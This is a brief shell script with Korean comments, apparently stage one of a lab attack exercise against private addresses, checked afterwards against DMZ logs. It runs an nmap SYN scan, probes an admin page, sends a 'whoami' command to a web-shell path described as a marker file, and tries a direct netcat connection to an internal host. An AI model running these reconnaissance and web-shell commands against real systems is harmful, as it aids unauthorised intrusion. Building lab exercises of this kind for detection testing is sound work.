#!/bin/sh
# [ATK] 단계 1 — 외부 정찰과 웹 접근
echo "S1 $(date -Is)"
sudo nmap -Pn -sS -p 22,80,443,8080 10.10.10.20          # 80 open, 나머지 filtered
curl -A "LabScanner/1.0" http://10.10.10.20/
curl -A "LabScanner/1.0" -o /dev/null -w "%{http_code}\n" http://10.10.10.20/admin
curl -A "LabScanner/1.0" "http://10.10.10.20/uploads/cmd.jsp?cmd=whoami"   # 웹셸 경로 접근 (표식 파일)
nc -vz -w 3 10.10.20.30 22                                 # 내부 직접 접근 시도 → FW-DROP
# [DMZ] 확인: sudo grep LabScanner /var/log/nginx/access.log
